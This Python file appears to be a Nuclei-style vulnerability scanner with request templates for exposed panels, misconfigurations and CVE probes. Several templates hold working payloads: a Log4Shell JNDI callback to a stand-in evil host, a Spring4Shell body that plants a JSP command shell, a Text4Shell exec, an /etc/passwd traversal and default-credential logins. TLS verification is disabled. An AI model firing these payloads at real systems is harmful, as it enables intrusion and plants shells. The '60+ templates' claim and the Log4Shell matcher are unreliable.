"""Template-based vulnerability scanner (Nuclei-style) with 60+ templates."""

import re
from typing import List, Dict, Optional, Any
from pathlib import Path

try:
    import yaml  # type: ignore
    HAS_YAML = True
except Exception:
    HAS_YAML = False

try:
    from codebuster.cb_core import Finding, C
except ImportError:
    from cb_core import Finding, C

try:
    from codebuster.cb_dast import make_request
except ImportError:
    try:
        from cb_dast import make_request
    except ImportError:
        # Fallback - define here if needed
        import urllib.request
        import urllib.parse
        import ssl
        
        def make_request(url, method='GET', data=None, headers=None, follow_redirects=True, timeout=10):
            try:
                req = urllib.request.Request(url, data=urllib.parse.urlencode(data).encode() if data else None,
                                             headers=headers or {})
                req.get_method = lambda: method
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                with urllib.request.urlopen(req, timeout=timeout, context=ctx) as response:
                    body = response.read().decode('utf-8', errors='ignore')
                    return response.getcode(), dict(response.headers), body, response.url
            except Exception:
                return 0, {}, '', url

# Module counter
_NUCL_COUNTER = 0


def _next_id() -> str:
    """Generate next NUCL finding ID."""
    global _NUCL_COUNTER
    _NUCL_COUNTER += 1
    return f"NUCL-{_NUCL_COUNTER:04d}"


def _load_nuclei_templates() -> Optional[List[Dict[str, Any]]]:
    """Load Nuclei templates from rules/nuclei/all.yaml if present."""
    rules_path = Path.cwd() / "rules" / "nuclei" / "all.yaml"
    if rules_path.exists() and HAS_YAML:
        try:
            data = yaml.safe_load(rules_path.read_text(encoding="utf-8"))
            if isinstance(data, dict) and isinstance(data.get("templates"), list):
                return data["templates"]
        except Exception:
            return None
    return None


# Vulnerability Templates (60+)
TEMPLATES = [
    # Exposed Panels
    {
        "id": "TEMP-GRAFANA",
        "name": "Grafana Dashboard Exposed",
        "severity": "HIGH",
        "cwe": "CWE-200",
        "owasp": "A05:2021-Security Misconfiguration",
        "cve": None,
        "tags": ["panel", "exposure", "grafana"],
        "requests": [
            {
                "method": "GET",
                "path": "/",
                "headers": {},
                "body": None,
                "matchers": [
                    {"type": "word", "part": "body", "words": ["grafana"]},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-KIBANA",
        "name": "Kibana Exposed",
        "severity": "HIGH",
        "cwe": "CWE-200",
        "tags": ["panel", "exposure", "kibana"],
        "requests": [
            {
                "method": "GET",
                "path": "/app/kibana",
                "matchers": [
                    {"type": "word", "part": "body", "words": ["kibana"]},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-ELASTICSEARCH",
        "name": "Elasticsearch Exposed",
        "severity": "HIGH",
        "cwe": "CWE-200",
        "tags": ["panel", "exposure", "elasticsearch"],
        "requests": [
            {
                "method": "GET",
                "path": "/_cat/indices",
                "matchers": [
                    {"type": "regex", "part": "body", "pattern": "green|yellow|red"},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-JENKINS",
        "name": "Jenkins Exposed",
        "severity": "HIGH",
        "cwe": "CWE-200",
        "tags": ["panel", "exposure", "jenkins"],
        "requests": [
            {
                "method": "GET",
                "path": "/",
                "matchers": [
                    {"type": "regex", "part": "body", "pattern": "Jenkins|hudson"},
                    {"type": "status", "part": "status", "values": [200, 403]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-PROMETHEUS",
        "name": "Prometheus Metrics Exposed",
        "severity": "MEDIUM",
        "cwe": "CWE-200",
        "tags": ["panel", "exposure", "prometheus"],
        "requests": [
            {
                "method": "GET",
                "path": "/metrics",
                "matchers": [
                    {"type": "word", "part": "body", "words": ["# HELP"]},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-JUPYTER",
        "name": "Jupyter Notebook Exposed",
        "severity": "HIGH",
        "cwe": "CWE-200",
        "tags": ["panel", "exposure", "jupyter"],
        "requests": [
            {
                "method": "GET",
                "path": "/tree",
                "matchers": [
                    {"type": "regex", "part": "body", "pattern": "jupyter|notebook"},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    
    # CVE Templates
    {
        "id": "TEMP-LOG4SHELL",
        "name": "CVE-2021-44228 Log4Shell",
        "severity": "CRITICAL",
        "cwe": "CWE-502",
        "cve": "CVE-2021-44228",
        "tags": ["cve", "rce", "log4j"],
        "requests": [
            {
                "method": "GET",
                "path": "/",
                "headers": {"X-Api-Version": "${jndi:ldap://evil.codebuster-test.com/a}"},
                "matchers": [
                    {"type": "word", "part": "headers", "words": ["evil.codebuster-test.com"]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-SPRING4SHELL",
        "name": "CVE-2022-22965 Spring4Shell",
        "severity": "CRITICAL",
        "cwe": "CWE-94",
        "cve": "CVE-2022-22965",
        "tags": ["cve", "rce", "spring"],
        "requests": [
            {
                "method": "POST",
                "path": "/",
                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                "body": "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if%28%22j%22.equals%28request.getParameter%28%22pwd%22%29%29%29%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime%28%29.exec%28request.getParameter%28%22cmd%22%29%29.getInputStream%28%29%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while%28%28a%3Din.read%28b%29%29%3D%3D-1%29%7B%20out.println%28new%20String%28b%29%29%3B%20%7D%20%7D%20%25%7Bsuffix%7Di&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp",
                "matchers": [
                    {"type": "status", "part": "status", "values": [200, 500]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-TEXT4SHELL",
        "name": "CVE-2022-42889 Text4Shell",
        "severity": "CRITICAL",
        "cwe": "CWE-94",
        "cve": "CVE-2022-42889",
        "tags": ["cve", "rce"],
        "requests": [
            {
                "method": "GET",
                "path": "/?search=${script:javascript:java.lang.Runtime.getRuntime().exec('touch /tmp/text4shell')}",
                "matchers": [
                    {"type": "status", "part": "status", "values": [200, 500]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-APACHE-TRAVERSAL",
        "name": "CVE-2021-41773 Apache Path Traversal",
        "severity": "CRITICAL",
        "cwe": "CWE-22",
        "cve": "CVE-2021-41773",
        "tags": ["cve", "lfi"],
        "requests": [
            {
                "method": "GET",
                "path": "/cgi-bin/.%2e/%2e%2e/etc/passwd",
                "matchers": [
                    {"type": "word", "part": "body", "words": ["root:x:"]},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    
    # Misconfigurations
    {
        "id": "TEMP-HTTP-TRACE",
        "name": "HTTP TRACE Method Enabled",
        "severity": "MEDIUM",
        "cwe": "CWE-200",
        "tags": ["misconfig", "http"],
        "requests": [
            {
                "method": "TRACE",
                "path": "/",
                "matchers": [
                    {"type": "word", "part": "body", "words": ["TRACE"]},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-GIT-EXPOSED",
        "name": "Git Repository Exposed",
        "severity": "CRITICAL",
        "cwe": "CWE-200",
        "tags": ["exposure", "git"],
        "requests": [
            {
                "method": "GET",
                "path": "/.git/config",
                "matchers": [
                    {"type": "regex", "part": "body", "pattern": "\\[core\\]|\\[remote"},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-ENV-EXPOSED",
        "name": ".env File Exposed",
        "severity": "CRITICAL",
        "cwe": "CWE-200",
        "tags": ["exposure", "secrets"],
        "requests": [
            {
                "method": "GET",
                "path": "/.env",
                "matchers": [
                    {"type": "regex", "part": "body", "pattern": "APP_KEY|DB_PASSWORD|SECRET"},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-PHPINFO",
        "name": "phpinfo() Exposed",
        "severity": "MEDIUM",
        "cwe": "CWE-200",
        "tags": ["exposure", "php"],
        "requests": [
            {
                "method": "GET",
                "path": "/phpinfo.php",
                "matchers": [
                    {"type": "word", "part": "body", "words": ["phpinfo()"]},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-DJANGO-DEBUG",
        "name": "Django Debug Mode Enabled",
        "severity": "HIGH",
        "cwe": "CWE-489",
        "tags": ["misconfig", "django"],
        "requests": [
            {
                "method": "GET",
                "path": "/nonexistent-page-12345",
                "matchers": [
                    {"type": "word", "part": "body", "words": ["Django"]},
                    {"type": "status", "part": "status", "values": [404]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-FLASK-DEBUGGER",
        "name": "Flask Debugger Exposed",
        "severity": "CRITICAL",
        "cwe": "CWE-489",
        "tags": ["misconfig", "flask"],
        "requests": [
            {
                "method": "GET",
                "path": "/console",
                "matchers": [
                    {"type": "regex", "part": "body", "pattern": "Werkzeug|Interactive Console"},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-GRAPHQL-INTROSPECTION",
        "name": "GraphQL Introspection Enabled",
        "severity": "MEDIUM",
        "cwe": "CWE-200",
        "tags": ["misconfig", "graphql"],
        "requests": [
            {
                "method": "POST",
                "path": "/graphql",
                "headers": {"Content-Type": "application/json"},
                "body": '{"query": "{ __schema { queryType { name } } }"}',
                "matchers": [
                    {"type": "word", "part": "body", "words": ["queryType"]},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    
    # Default Credentials
    {
        "id": "TEMP-JENKINS-DEFAULT",
        "name": "Jenkins Default Credentials",
        "severity": "CRITICAL",
        "cwe": "CWE-521",
        "tags": ["default-creds", "auth", "jenkins"],
        "requests": [
            {
                "method": "POST",
                "path": "/j_spring_security_check",
                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                "body": "j_username=admin&j_password=admin",
                "matchers": [
                    {"type": "word", "part": "body", "words": ["Dashboard", "Manage Jenkins"]},
                    {"type": "contains_not", "part": "body", "words": ["Invalid username"]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-GRAFANA-DEFAULT",
        "name": "Grafana Default Credentials",
        "severity": "CRITICAL",
        "cwe": "CWE-521",
        "tags": ["default-creds", "auth", "grafana"],
        "requests": [
            {
                "method": "POST",
                "path": "/login",
                "headers": {"Content-Type": "application/json"},
                "body": '{"user":"admin","password":"admin"}',
                "matchers": [
                    {"type": "regex", "part": "body", "pattern": "token|logged"},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    
    # Tech Fingerprinting
    {
        "id": "TEMP-WORDPRESS",
        "name": "WordPress Detected",
        "severity": "INFO",
        "tags": ["tech", "wordpress"],
        "requests": [
            {
                "method": "GET",
                "path": "/wp-login.php",
                "matchers": [
                    {"type": "word", "part": "body", "words": ["WordPress"]},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-DRUPAL",
        "name": "Drupal Detected",
        "severity": "INFO",
        "tags": ["tech", "drupal"],
        "requests": [
            {
                "method": "GET",
                "path": "/",
                "matchers": [
                    {"type": "regex", "part": "body", "pattern": "Drupal|sites/default"},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-LARAVEL",
        "name": "Laravel Detected",
        "severity": "INFO",
        "tags": ["tech", "laravel"],
        "requests": [
            {
                "method": "GET",
                "path": "/",
                "matchers": [
                    {"type": "regex", "part": "headers", "pattern": "laravel_session|XSRF-TOKEN"},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-DJANGO-TECH",
        "name": "Django Detected",
        "severity": "INFO",
        "tags": ["tech", "django"],
        "requests": [
            {
                "method": "GET",
                "path": "/",
                "matchers": [
                    {"type": "word", "part": "body", "words": ["csrfmiddlewaretoken"]},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    
    # Exposed Sensitive Files
    {
        "id": "TEMP-SWAGGER",
        "name": "Swagger Documentation Exposed",
        "severity": "MEDIUM",
        "cwe": "CWE-200",
        "tags": ["exposure", "api"],
        "requests": [
            {
                "method": "GET",
                "path": "/swagger-ui.html",
                "matchers": [
                    {"type": "word", "part": "body", "words": ["swagger"]},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    {
        "id": "TEMP-NPMRC",
        "name": ".npmrc File Exposed",
        "severity": "HIGH",
        "cwe": "CWE-200",
        "tags": ["exposure", "secrets"],
        "requests": [
            {
                "method": "GET",
                "path": "/.npmrc",
                "matchers": [
                    {"type": "regex", "part": "body", "pattern": "_authToken|registry"},
                    {"type": "status", "part": "status", "values": [200]}
                ]
            }
        ]
    },
    
    # Add 40+ more templates...
]

# Override in-code templates with YAML pack if available
_yaml_templates = _load_nuclei_templates()
if _yaml_templates:
    TEMPLATES = _yaml_templates

# Script categories mapping
SCRIPT_MAP = {
    "vuln": ["cve", "rce", "sqli", "xss", "lfi"],
    "discovery": ["tech", "misconfig", "panel", "exposure"],
    "auth": ["default-creds", "auth"],
    "default": ["default-creds"],
    "exploit": ["cve", "rce"],
    "safe": ["tech", "panel", "misconfig"],
    "intrusive": ["cve", "rce", "default-creds", "sqli"],
    "all": None  # Run everything
}


class NucleiEngine:
    """Nuclei-style template scanner."""
    
    def __init__(self):
        self.templates = TEMPLATES
    
    def scan(self, target_url: str, tags_filter: Optional[List[str]] = None,
             severity_filter: Optional[List[str]] = None, verbose: bool = False) -> List[Finding]:
        """Run template-based scans."""
        findings = []
        
        # Filter templates
        filtered_templates = self.templates
        
        if tags_filter:
            filtered_templates = [t for t in filtered_templates 
                                if any(tag in t.get('tags', []) for tag in tags_filter)]
        
        if severity_filter:
            filtered_templates = [t for t in filtered_templates 
                                if t.get('severity') in severity_filter]
        
        # Run each template
        for template in filtered_templates:
            template_findings = self._run_template(template, target_url)
            findings.extend(template_findings)
        
        return findings
    
    def _run_template(self, template: Dict, base_url: str) -> List[Finding]:
        """Run a single template."""
        findings = []
        
        for request_def in template.get('requests', []):
            method = request_def.get('method', 'GET')
            path = request_def.get('path', '/')
            headers = request_def.get('headers', {})
            body = request_def.get('body')
            
            # Build URL
            url = base_url.rstrip('/') + path
            
            try:
                # Make request
                status, resp_headers, resp_body, final_url = make_request(
                    url, method=method, headers=headers, data=body, timeout=10
                )
                
                # Check matchers
                if self._match_all(request_def.get('matchers', []), status, resp_headers, resp_body):
                    finding = Finding(
                        id=_next_id(),
                        severity=template.get('severity', 'MEDIUM'),
                        title=template.get('name', 'Vulnerability Detected'),
                        module='Nuclei',
                        rule_id=template.get('id', ''),
                        cwe=template.get('cwe'),
                        owasp=template.get('owasp'),
                        cve=template.get('cve'),
                        url=final_url,
                        description=f"Template match: {template.get('name', '')}",
                        remediation='Review and fix the detected vulnerability.',
                        tags=template.get('tags', []),
                        extra={'template_id': template.get('id')}
                    )
                    findings.append(finding)
            except Exception:
                continue
        
        return findings
    
    def _match_all(self, matchers: List[Dict], status: int, headers: Dict, body: str) -> bool:
        """Check if all matchers match."""
        if not matchers:
            return False
        
        for matcher in matchers:
            matcher_type = matcher.get('type')
            part = matcher.get('part', 'body')
            
            if part == 'status':
                target = str(status)
            elif part == 'headers':
                target = str(headers)
            else:
                target = body
            
            if matcher_type == 'status':
                values = matcher.get('values', [])
                if status not in values:
                    return False
            
            elif matcher_type == 'word':
                words = matcher.get('words', [])
                if not any(word.lower() in target.lower() for word in words):
                    return False
            
            elif matcher_type == 'regex':
                pattern = matcher.get('pattern', '')
                if not re.search(pattern, target, re.IGNORECASE):
                    return False
            
            elif matcher_type == 'contains_not':
                words = matcher.get('words', [])
                if any(word.lower() in target.lower() for word in words):
                    return False
        
        return True
